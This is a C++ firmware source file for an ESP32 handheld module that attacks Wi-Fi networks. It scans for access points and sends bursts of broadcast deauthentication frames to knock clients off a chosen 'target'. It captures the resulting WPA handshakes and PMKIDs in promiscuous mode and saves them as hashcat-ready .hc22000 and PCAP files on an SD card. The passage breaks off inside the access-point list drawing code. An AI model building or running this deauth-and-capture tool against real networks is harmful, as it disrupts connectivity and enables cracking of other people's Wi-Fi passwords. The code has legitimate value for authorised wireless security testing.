// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// Figlicious2 EAPOL/PMKID Capture Module
// 4-way handshake capture with on-device PMKID extraction
// Outputs: hashcat .hc22000 + standard PCAP to SD card
// Created: 2026-02-16
//
// PMKID extraction from EAPOL msg1 RSN IE — on-device extraction.
// FIGlicious extracts the PMKID on-device and writes hashcat-ready .hc22000.
//
// Ported to pure ESP-IDF (no Arduino compatibility layer).
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

#include "collections_eap.h"
#include "henny_penny_font.h"
#include "icon.h"

#include <cstdarg>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>

#include "driver/sdspi_host.h"
#include "driver/spi_common.h"
#include "esp_err.h"
#include "esp_log.h"
#include "esp_system.h"
#include "esp_timer.h"
#include "esp_vfs_fat.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "sdkconfig.h"

#include "board/board_profile.hpp"
#include "bsp/color.hpp"
#include "bsp/display.hpp"
#include "bsp/touch.hpp"

namespace figlicious::bsp {}
namespace CollectionsEap {

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// LOGGING
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static constexpr const char* kTag = "CE";

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// CONFIGURATION
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

#define CE_MAX_APS          32      // Max APs to show in scan list
#define CE_MAX_FRAME_LEN    400     // Max EAPOL frame we'll store
#define CE_DEAUTH_BURST     30      // Deauth frames per burst — 30 proven to force client reauth
#define CE_DEAUTH_DELAY_MS  10      // Delay between deauth frames (ms)
#define CE_DEAUTH_INTERVAL  3000    // Continuous deauth interval (3s listen window for handshake capture)
#define CE_DISPLAY_MS       500     // Display update interval
#define CE_BLINK_MS         400     // Blink interval
#define CE_PCAP_DIR         "/sdcard/eapol"
#define CE_HC22000_DIR      "/sdcard/eapol"

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// DRIVER REFERENCES (owned by main.cpp)
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static bsp::Display* gDisplay = nullptr;
static bsp::Touch*   gTouch   = nullptr;

void CollectionsEap::setDisplay(bsp::Display& display) { gDisplay = &display; }
void CollectionsEap::setTouch(bsp::Touch& touch)   { gTouch   = &touch; }

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// STATE
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

enum Phase { PHASE_SCAN, PHASE_CAPTURE };
static Phase currentPhase = PHASE_SCAN;
static bool exitRequested = false;

// AP scan results
struct APInfo {
    uint8_t bssid[6];
    char ssid[33];
    int rssi;
    uint8_t channel;
    uint8_t authMode;
};
static APInfo apList[CE_MAX_APS];
static int apCount = 0;
static int selectedAP = -1;

// Pagination
static int ceCurrentPage = 0;
static const int CE_APS_PER_PAGE = 12;

// Capture state
static volatile uint32_t packetCount = 0;
static volatile uint32_t eapolCount = 0;
static volatile bool hasMsg1 = false;
static volatile bool hasMsg2 = false;
static volatile bool hasMsg3 = false;
static volatile bool hasMsg4 = false;
static volatile bool hasPMKID = false;
static volatile bool hasHandshake = false;

// Stored frame data (written by callback, read by main loop)
static uint8_t msg1Frame[CE_MAX_FRAME_LEN];
static uint16_t msg1Len = 0;
static uint8_t msg2Frame[CE_MAX_FRAME_LEN];
static uint16_t msg2Len = 0;
static uint8_t beaconFrame[512];
static uint16_t beaconLen = 0;

// Extracted crypto material
static uint8_t pmkidBytes[16];
static uint8_t anonceBytes[32];     // ANonce from msg1
static uint8_t micBytes[16];        // MIC from msg2
static uint8_t staMAC[6];           // Client MAC from msg2

// Timing
static unsigned long captureStartTime = 0;
static unsigned long lastDisplayUpdate = 0;
static unsigned long lastBlink = 0;
static bool deauthRunning = false;
static unsigned long lastDeauthSend = 0;
static bool blinkState = false;

// SD state
static bool sdReady = false;
static bool savedPMKID = false;
static bool savedHandshake = false;
static bool notifiedCapture = false;  // Alert + auto-save fired for this capture
static unsigned long scanReturnTime = 0;  // Timestamp when we returned to scan from capture

// Deauth spinner — skull loading animation with FIGlicious gradient
static int deauthAnimFrame = 0;
static const unsigned char* skullFrames[] = {
    bitmap_icon_skull_loading_1,  bitmap_icon_skull_loading_2,
    bitmap_icon_skull_loading_3,  bitmap_icon_skull_loading_4,
    bitmap_icon_skull_loading_5,  bitmap_icon_skull_loading_6,
    bitmap_icon_skull_loading_7,  bitmap_icon_skull_loading_8,
    bitmap_icon_skull_loading_9,  bitmap_icon_skull_loading_10
};
#define SKULL_FRAME_COUNT 10
// Red gradient: very dark red → very bright red
static const uint16_t gradientColors[] = {
    0x2000,  // Nearly black red
    0x4000,  // Very dark red
    0x6000,  // Dark red
    0x8000,  // Medium-dark red
    0xA000,  // Medium red
    0xC000,  // Medium-bright red
    0xD800,  // Bright red
    0xE800,  // Very bright red
    0xF800,  // Full red
    0xF8A0   // Hot red (slight orange glow)
};
#define GRADIENT_COUNT 10

// WiFi cleanup — ESP-IDF only.
// NEVER call esp_wifi_deinit() while other modules (Karma, Deauther) may need WiFi.
static void wifiFullDeinit() {
    ESP_LOGI(kTag, "wifiFullDeinit START");
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_stop();
    delayMs(50);
    ESP_LOGI(kTag, "wifiFullDeinit END");
}

static void delayMs(unsigned long ms) {
    vTaskDelay(pdMS_TO_TICKS(ms));
}

static unsigned long millisNow() {
    return static_cast<unsigned long>(esp_timer_get_time() / 1000ULL);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// DISPLAY HELPERS
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static bool drawReady() {
    return gDisplay != nullptr && gDisplay->ready();
}

static void fillScreen(uint16_t color) {
    if (drawReady()) gDisplay->fillScreen(color);
}

static void fillRect(int x, int y, int w, int h, uint16_t color) {
    if (drawReady()) gDisplay->fillRect(x, y, w, h, color);
}

static void drawRect(int x, int y, int w, int h, uint16_t color) {
    if (drawReady()) gDisplay->drawRect(x, y, w, h, color);
}

static void drawRoundRect(int x, int y, int w, int h, int r, uint16_t color) {
    // Rounded rect not provided by bsp::Display; emulate with drawRect.
    if (drawReady()) gDisplay->drawRect(x, y, w, h, color);
}

static void fillRoundRect(int x, int y, int w, int h, int r, uint16_t color) {
    if (drawReady()) gDisplay->fillRect(x, y, w, h, color);
}

static void drawLine(int x0, int y0, int x1, int y1, uint16_t color) {
    // bsp::Display has no drawLine; emulate horizontal lines with fillRect.
    if (!drawReady()) return;
    if (y0 == y1) {
        gDisplay->fillRect(x0, y0, x1 - x0 + 1, 1, color);
    }
    // Vertical/diagonal lines: no-op (not used by this module).
}

static void drawBitmap(int x, int y, int w, int h,
                       const std::uint16_t* pixels, int scale = 1) {
    if (drawReady()) gDisplay->drawBitmap(x, y, w, h, pixels, scale);
}

static void drawText(int x, int y, const char* text, uint16_t fg, uint16_t bg, uint8_t scale = 1) {
    if (drawReady()) gDisplay->drawText(x, y, text, fg, bg, scale);
}

static void setTextColor(uint16_t color) {
    // bsp::Display::drawText takes fg/bg per call; color stored for draw calls.
    (void)color;
}

static void setTextSize(uint8_t size) {
    // bsp::Display::drawText takes scale per call.
    (void)size;
}

static void setCursor(int x, int y) {
    // bsp::Display::drawText takes x/y per call.
    (void)x; (void)y;
}

static void print(const char* text) {
    // bsp::Display has no print(); use drawText at cursor (not tracked).
    (void)text;
}

static void printfAt(int x, int y, const char* fmt, ...) {
    if (!drawReady()) return;
    char buf[128];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buf, sizeof(buf), fmt, args);
    va_end(args);
    gDisplay->drawText(x, y, buf, figlicious::bsp::kWhite, figlicious::bsp::kBlack, 1);
}

// Touch helpers — ported from touch_buttons.h / getTouchPoint
static bool getTouchPoint(uint16_t* tx, uint16_t* ty) {
    if (!gTouch || !gTouch->ready()) return false;
    bsp::Touch::Sample s = gTouch->read();
    if (!s.pressed) return false;
    int x = 0, y = 0;
    if (gTouch->mapToScreen(s, gDisplay ? gDisplay->width() : 320,
                            gDisplay ? gDisplay->height() : 240, &x, &y)) {
        *tx = static_cast<uint16_t>(x);
        *ty = static_cast<uint16_t>(y);
        return true;
    }
    return false;
}

static void waitForTouchRelease() {
    if (!gTouch) return;
    // Poll until touch releases.
    for (int i = 0; i < 100; ++i) {
        bsp::Touch::Sample s = gTouch->read();
        if (!s.pressed) break;
        vTaskDelay(pdMS_TO_TICKS(10));
    }
}

// Color palette (RGB565). Mirrors shared.h theme colors.
static constexpr uint16_t C_MAGENTA = 0xF81F;
static constexpr uint16_t C_HOTPINK = 0xF81F;
static constexpr uint16_t C_DARK    = 0x2841;
static constexpr uint16_t C_BLACK   = 0x0000;
static constexpr uint16_t C_GUNMETAL= 0x18E3;
static constexpr uint16_t C_VIOLET  = 0xA0A0;
static constexpr uint16_t C_GREEN   = 0x07E0;

// Icon bitmaps (monochrome 1bpp -> RGB565 at draw time)
// Reuse icon.h 16x16 byte arrays: convert each byte row to 16 pixels.
// We draw them as 16x16 bitmaps where a set bit = foreground color.
static void drawMonoIcon(int x, int y, const unsigned char* bits, uint16_t color) {
    if (!drawReady()) return;
    // icon.h bitmaps are 16 bytes per row? No — 16x16px stored as 32 bytes (2 bytes/row packed MSB-first).
    // Each row: 2 bytes, bit 15 = leftmost pixel.
    std::uint16_t pixels[16 * 16];
    for (int row = 0; row < 16; ++row) {
        uint16_t bitsRow = (static_cast<uint16_t>(bits[row * 2]) << 8) | bits[row * 2 + 1];
        for (int col = 0; col < 16; ++col) {
            bool on = (bitsRow >> (15 - col)) & 0x1;
            pixels[row * 16 + col] = on ? color : C_BLACK;
        }
    }
    gDisplay->drawBitmap(x, y, 16, 16, pixels, 1);
}

// Nosifer->HennyPenny glitch text replacement: draw bold text with a glitch shadow.
static void drawGlitchText(int y, const char* text) {
    if (!drawReady()) return;
    // Drop shadow
    gDisplay->drawText(11, y + 1, text, C_BLACK, C_BLACK, 2);
    gDisplay->drawText(10, y, text, C_MAGENTA, C_BLACK, 2);
}

// Status bar
static void drawStatusBar() {
    if (!drawReady()) return;
    fillRect(0, 0, 320, 24, C_DARK);
    drawText(5, 4, "COLLECTIONS EAP", C_MAGENTA, C_DARK, 1);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// HEX HELPERS
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void bytesToHex(const uint8_t* bytes, int len, char* out) {
    for (int i = 0; i < len; i++) {
        sprintf(out + (i * 2), "%02x", bytes[i]);
    }
    out[len * 2] = '\0';
}

static void macToHexStr(const uint8_t* mac, char* out) {
    bytesToHex(mac, 6, out);
}

static void ssidToHex(const char* ssid, char* out) {
    int len = static_cast<int>(strlen(ssid));
    bytesToHex(reinterpret_cast<const uint8_t*>(ssid), len, out);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// EAPOL FRAME PARSING
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static bool isEAPOL(const uint8_t* payload, int len) {
    if (len < 36) return false;
    if (payload[24] == 0xAA && payload[25] == 0xAA && payload[26] == 0x03 &&
        payload[27] == 0x00 && payload[28] == 0x00 && payload[29] == 0x00 &&
        payload[30] == 0x88 && payload[31] == 0x8E) {
        return true;
    }
    if ((payload[0] & 0xF0) == 0x80) {
        if (len < 38) return false;
        if (payload[26] == 0xAA && payload[27] == 0xAA && payload[28] == 0x03 &&
            payload[29] == 0x00 && payload[30] == 0x00 && payload[31] == 0x00 &&
            payload[32] == 0x88 && payload[33] == 0x8E) {
            return true;
        }
    }
    return false;
}

static int getEapolOffset(const uint8_t* payload) {
    if ((payload[0] & 0xF0) == 0x80) return 34;
    return 32;
}

static int classifyMessage(const uint8_t* payload, int len) {
    int eapolOff = getEapolOffset(payload);
    int keyInfoOff = eapolOff + 5;
    if (len < keyInfoOff + 2) return -1;
    uint16_t keyInfo = ((uint16_t)payload[keyInfoOff] << 8) | payload[keyInfoOff + 1];
    bool install = keyInfo & (1 << 6);
    bool ack     = keyInfo & (1 << 7);
    bool mic     = keyInfo & (1 << 8);
    bool secure  = keyInfo & (1 << 9);
    if (ack && !mic && !install)            return 1;
    if (!ack && mic && !install && !secure) return 2;
    if (ack && mic && install)              return 3;
    if (!ack && mic && !install && secure)  return 4;
    return -1;
}

static void extractANonce(const uint8_t* payload) {
    int eapolOff = getEapolOffset(payload);
    int nonceOff = eapolOff + 4 + 13;
    memcpy(anonceBytes, payload + nonceOff, 32);
}

static void extractMIC(const uint8_t* payload) {
    int eapolOff = getEapolOffset(payload);
    int micOff = eapolOff + 4 + 77;
    memcpy(micBytes, payload + micOff, 16);
}

static void extractSTAMac(const uint8_t* payload) {
    memcpy(staMAC, payload + 10, 6);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// PMKID EXTRACTION
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static bool extractPMKID(const uint8_t* payload, int len) {
    int eapolOff = getEapolOffset(payload);
    int kdLenOff = eapolOff + 4 + 93;
    if (len < kdLenOff + 2) return false;
    uint16_t keyDataLen = ((uint16_t)payload[kdLenOff] << 8) | payload[kdLenOff + 1];
    int kdStart = eapolOff + 4 + 95;
    if (len < kdStart + static_cast<int>(keyDataLen)) return false;
    if (keyDataLen < 22) return false;
    const uint8_t* kd = payload + kdStart;
    int pos = 0;
    while (pos + 2 <= static_cast<int>(keyDataLen)) {
        uint8_t tag = kd[pos];
        uint8_t tagLen = kd[pos + 1];
        if (pos + 2 + tagLen > static_cast<int>(keyDataLen)) break;
        if (tag == 0xDD && tagLen >= 20) {
            if (kd[pos + 2] == 0x00 && kd[pos + 3] == 0x0F &&
                kd[pos + 4] == 0xAC && kd[pos + 5] == 0x04) {
                memcpy(pmkidBytes, kd + pos + 6, 16);
                return true;
            }
        }
        pos += 2 + tagLen;
    }
    return false;
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// PCAP WRITING (ESP-IDF VFS / stdio)
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static FILE* pcapFile = nullptr;

static bool pcapOpen(const char* filename) {
    if (pcapFile) fclose(pcapFile);
    pcapFile = std::fopen(filename, "wb");
    if (!pcapFile) return false;
    uint32_t magic = 0xa1b2c3d4;
    uint16_t verMaj = 2, verMin = 4;
    uint32_t thiszone = 0, sigfigs = 0;
    uint32_t snaplen = 2500;
    uint32_t network = 105;  // LINKTYPE_IEEE802_11
    std::fwrite(&magic, 4, 1, pcapFile);
    std::fwrite(&verMaj, 2, 1, pcapFile);
    std::fwrite(&verMin, 2, 1, pcapFile);
    std::fwrite(&thiszone, 4, 1, pcapFile);
    std::fwrite(&sigfigs, 4, 1, pcapFile);
    std::fwrite(&snaplen, 4, 1, pcapFile);
    std::fwrite(&network, 4, 1, pcapFile);
    std::fflush(pcapFile);
    return true;
}

static void pcapWritePacket(const uint8_t* data, uint16_t len) {
    if (!pcapFile) return;
    uint32_t nowSec = millisNow() / 1000;
    uint32_t nowUsec = (millisNow() % 1000) * 1000;
    uint32_t inclLen = len;
    uint32_t origLen = len;
    std::fwrite(&nowSec, 4, 1, pcapFile);
    std::fwrite(&nowUsec, 4, 1, pcapFile);
    std::fwrite(&inclLen, 4, 1, pcapFile);
    std::fwrite(&origLen, 4, 1, pcapFile);
    std::fwrite(data, len, 1, pcapFile);
    std::fflush(pcapFile);
}

static void pcapClose() {
    if (pcapFile) {
        fclose(pcapFile);
        pcapFile = nullptr;
    }
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// HASHCAT .hc22000 WRITING
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static bool writeHC22000_PMKID(const char* filename) {
    FILE* f = std::fopen(filename, "a");
    if (!f) return false;
    char pmkidHex[33], apMacHex[13], staMacHex[13], ssidHex[65];
    bytesToHex(pmkidBytes, 16, pmkidHex);
    macToHexStr(apList[selectedAP].bssid, apMacHex);
    macToHexStr(staMAC, staMacHex);
    ssidToHex(apList[selectedAP].ssid, ssidHex);
    std::fprintf(f, "WPA*01*%s*%s*%s*%s***\n", pmkidHex, apMacHex, staMacHex, ssidHex);
    std::fclose(f);
    return true;
}

static bool writeHC22000_Handshake(const char* filename) {
    FILE* f = std::fopen(filename, "a");
    if (!f) return false;
    char micHex[33], apMacHex[13], staMacHex[13], ssidHex[65], anonceHex[65];
    bytesToHex(micBytes, 16, micHex);
    macToHexStr(apList[selectedAP].bssid, apMacHex);
    macToHexStr(staMAC, staMacHex);
    ssidToHex(apList[selectedAP].ssid, ssidHex);
    bytesToHex(anonceBytes, 32, anonceHex);

    int eapolOff = getEapolOffset(msg2Frame);
    int eapolFrameLen = msg2Len - eapolOff;
    if (eapolFrameLen <= 0 || eapolFrameLen > CE_MAX_FRAME_LEN) {
        std::fclose(f);
        return false;
    }

    uint8_t eapolCopy[CE_MAX_FRAME_LEN];
    memcpy(eapolCopy, msg2Frame + eapolOff, eapolFrameLen);
    if (eapolFrameLen >= 97) {
        memset(eapolCopy + 81, 0, 16);
    }

    char* eapolHex = static_cast<char*>(malloc(eapolFrameLen * 2 + 1));
    if (!eapolHex) { std::fclose(f); return false; }
    bytesToHex(eapolCopy, eapolFrameLen, eapolHex);

    std::fprintf(f, "WPA*02*%s*%s*%s*%s*%s*%s*00\n",
                 micHex, apMacHex, staMacHex, ssidHex, anonceHex, eapolHex);

    free(eapolHex);
    std::fclose(f);
    return true;
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// PROMISCUOUS CALLBACK
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void IRAM_ATTR promiscuousCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t* pkt = reinterpret_cast<wifi_promiscuous_pkt_t*>(buf);
    const uint8_t* payload = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    packetCount++;

    uint16_t frameCtrl = (uint16_t)payload[0] | ((uint16_t)payload[1] << 8);
    uint8_t frameType = (frameCtrl & 0x0C) >> 2;
    uint8_t frameSubType = (frameCtrl & 0xF0) >> 4;

    if (frameType == 0x00 && frameSubType == 0x08 && beaconLen == 0) {
        if (selectedAP >= 0 && memcmp(payload + 16, apList[selectedAP].bssid, 6) == 0) {
            int copyLen = len;
            if (copyLen > static_cast<int>(sizeof(beaconFrame))) copyLen = sizeof(beaconFrame);
            memcpy(beaconFrame, payload, copyLen);
            beaconLen = copyLen;
        }
    }

    if (!isEAPOL(payload, len)) return;

    bool matchesTarget = false;
    if (selectedAP >= 0) {
        if (memcmp(payload + 4, apList[selectedAP].bssid, 6) == 0 ||
            memcmp(payload + 10, apList[selectedAP].bssid, 6) == 0 ||
            memcmp(payload + 16, apList[selectedAP].bssid, 6) == 0) {
            matchesTarget = true;
        }
    }
    if (!matchesTarget) return;

    eapolCount++;

    int msgNum = classifyMessage(payload, len);
    int copyLen = len;
    if (copyLen > CE_MAX_FRAME_LEN) copyLen = CE_MAX_FRAME_LEN;

    switch (msgNum) {
        case 1:
            hasMsg1 = true;
            memcpy(msg1Frame, payload, copyLen);
            msg1Len = copyLen;
            extractANonce(payload);
            if (extractPMKID(payload, len)) {
                memcpy(staMAC, payload + 4, 6);
                hasPMKID = true;
            }
            break;
        case 2:
            hasMsg2 = true;
            memcpy(msg2Frame, payload, copyLen);
            msg2Len = copyLen;
            extractMIC(payload);
            extractSTAMac(payload);
            if (hasMsg1) hasHandshake = true;
            break;
        case 3:
            hasMsg3 = true;
            break;
        case 4:
            hasMsg4 = true;
            break;
    }
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// DEAUTH INJECTION
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void sendDeauth() {
    if (selectedAP < 0) return;

    uint8_t deauthFrame[26] = {
        0xC0, 0x00,
        0x00, 0x00,
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00,
        0x07, 0x00
    };
    memcpy(deauthFrame + 10, apList[selectedAP].bssid, 6);
    memcpy(deauthFrame + 16, apList[selectedAP].bssid, 6);

    esp_wifi_set_channel(apList[selectedAP].channel, WIFI_SECOND_CHAN_NONE);

    int ok = 0, fail = 0;
    for (int i = 0; i < CE_DEAUTH_BURST; i++) {
        esp_err_t ret = esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
        if (ret == ESP_OK) ok++; else fail++;
        delayMs(CE_DEAUTH_DELAY_MS);
    }
    ESP_LOGI(kTag, "DEAUTH ch%d: %d OK, %d FAIL",
             apList[selectedAP].channel, ok, fail);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// WIFI INIT / CLEANUP
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void initPromiscuous() {
    ESP_LOGI(kTag, "initPromiscuous: AP=%d ch=%d", selectedAP, apList[selectedAP].channel);

    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);

    esp_wifi_set_mode(WIFI_MODE_APSTA);
    esp_wifi_start();
    delayMs(50);

    wifi_config_t apConfig;
    memset(&apConfig, 0, sizeof(apConfig));
    apConfig.ap.ssid_len = 0;
    apConfig.ap.channel = apList[selectedAP].channel;
    apConfig.ap.authmode = WIFI_AUTH_OPEN;
    apConfig.ap.ssid_hidden = 1;
    apConfig.ap.max_connection = 0;
    apConfig.ap.beacon_interval = 60000;
    esp_wifi_set_config(WIFI_IF_AP, &apConfig);

    esp_wifi_set_max_tx_power(82);
    esp_wifi_set_ps(WIFI_PS_NONE);
    esp_wifi_set_channel(apList[selectedAP].channel, WIFI_SECOND_CHAN_NONE);

    wifi_mode_t mCheck;
    esp_wifi_get_mode(&mCheck);
    ESP_LOGI(kTag, "initPromiscuous: WiFi mode = %d (expect 3=APSTA)", (int)mCheck);

    wifi_promiscuous_filter_t filt;
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);
    esp_wifi_set_promiscuous(true);
}

static void stopPromiscuous() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// SD CARD INIT (ESP-IDF VFS)
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void initSD() {
    // SD is mounted by main.cpp's bsp::SdCard at /sdcard. Just ensure the dir exists.
    sdReady = true;
    char dir[64];
    snprintf(dir, sizeof(dir), "%s", CE_PCAP_DIR);
    // Try to create; ignore if exists.
    std::mkdir(dir, 0777);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// SAVE CAPTURES
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void saveCaptures() {
    if (!sdReady || selectedAP < 0) return;

    char safeSSID[33];
    strncpy(safeSSID, apList[selectedAP].ssid, 32);
    safeSSID[32] = '\0';
    for (int i = 0; safeSSID[i]; i++) {
        if (safeSSID[i] == ' ' || safeSSID[i] == '/' || safeSSID[i] == '\\') {
            safeSSID[i] = '_';
        }
    }

    char pcapPath[80], hcPath[80];
    snprintf(pcapPath, sizeof(pcapPath), "%s/%s.pcap", CE_PCAP_DIR, safeSSID);
    snprintf(hcPath, sizeof(hcPath), "%s/%s.hc22000", CE_HC22000_DIR, safeSSID);

    if (pcapOpen(pcapPath)) {
        if (beaconLen > 0) pcapWritePacket(beaconFrame, beaconLen);
        if (msg1Len > 0) pcapWritePacket(msg1Frame, msg1Len);
        if (msg2Len > 0) pcapWritePacket(msg2Frame, msg2Len);
        pcapClose();
        ESP_LOGI(kTag, "PCAP saved: %s", pcapPath);
    }

    if (hasPMKID && !savedPMKID) {
        if (writeHC22000_PMKID(hcPath)) {
            savedPMKID = true;
            ESP_LOGI(kTag, "PMKID saved: %s", hcPath);
        }
    }
    if (hasHandshake && !savedHandshake) {
        if (writeHC22000_Handshake(hcPath)) {
            savedHandshake = true;
            ESP_LOGI(kTag, "Handshake saved: %s", hcPath);
        }
    }
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// UI: AP SCAN/SELECT SCREEN
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void drawScanScreen() {
    fillScreen(C_BLACK);
    drawStatusBar();
    drawGlitchText(55, "COLLECTIONS EAP");
    drawLine(0, 58, 320, 58, C_HOTPINK);
    drawText(10, 65, "Scanning for targets...", C_MAGENTA, C_BLACK, 1);
}

static void runAPScan() {
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_disconnect();
    delayMs(100);

    uint16_t number = CE_MAX_APS;
    wifi_ap_record_t apInfo[CE_MAX_APS];
    esp_err_t err = esp_wifi_scan_start(nullptr, true);
    if (err != ESP_OK) {
        ESP_LOGE(kTag, "scan start failed: %s", esp_err_to_name(err));
        apCount = 0;
        return;
    }
    err = esp_wifi_scan_get_ap_records(&number, apInfo);
    if (err != ESP_OK) {
        ESP_LOGE(kTag, "scan get records failed: %s", esp_err_to_name(err));
        apCount = 0;
        return;
    }
    apCount = 0;
    for (int i = 0; i < number && apCount < CE_MAX_APS; i++) {
        memcpy(apList[apCount].bssid, apInfo[i].bssid, 6);
        strncpy(apList[apCount].ssid, reinterpret_cast<const char*>(apInfo[i].ssid), 32);
        apList[apCount].ssid[32] = '\0';
        apList[apCount].rssi = apInfo[i].rssi;
        apList[apCount].channel = apInfo[i].primary;
        apList[apCount].authMode = static_cast<uint8_t>(apInfo[i].authmode);
        apCount++;
    }
    esp_wifi_scan_clear_cache();
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
}

static void drawAPList() {
    fillRect(0, 60, 320, 240 - 60, C_BLACK);

    drawText(10, 62, "SSID", C_HOTPINK, C_BLACK, 1);
    drawText(160, 62, "CH", C_HOTPINK, C_BLACK, 1);
    drawText(185, 62, "RSSI", C_HOTPINK, C_BLACK, 1);
    drawText(295, 62, "ENC", C_HOTPINK, C_BLACK, 1);
    drawLine(5, 72, 300, 72, C_VIOLET);

    int totalPages = (apCount + CE_APS_PER_PAGE - 1) / CE_APS_PER_PAGE;
    if (ceCurrentPage >= totalPages) ceCurrentPage = totalPages - 1;
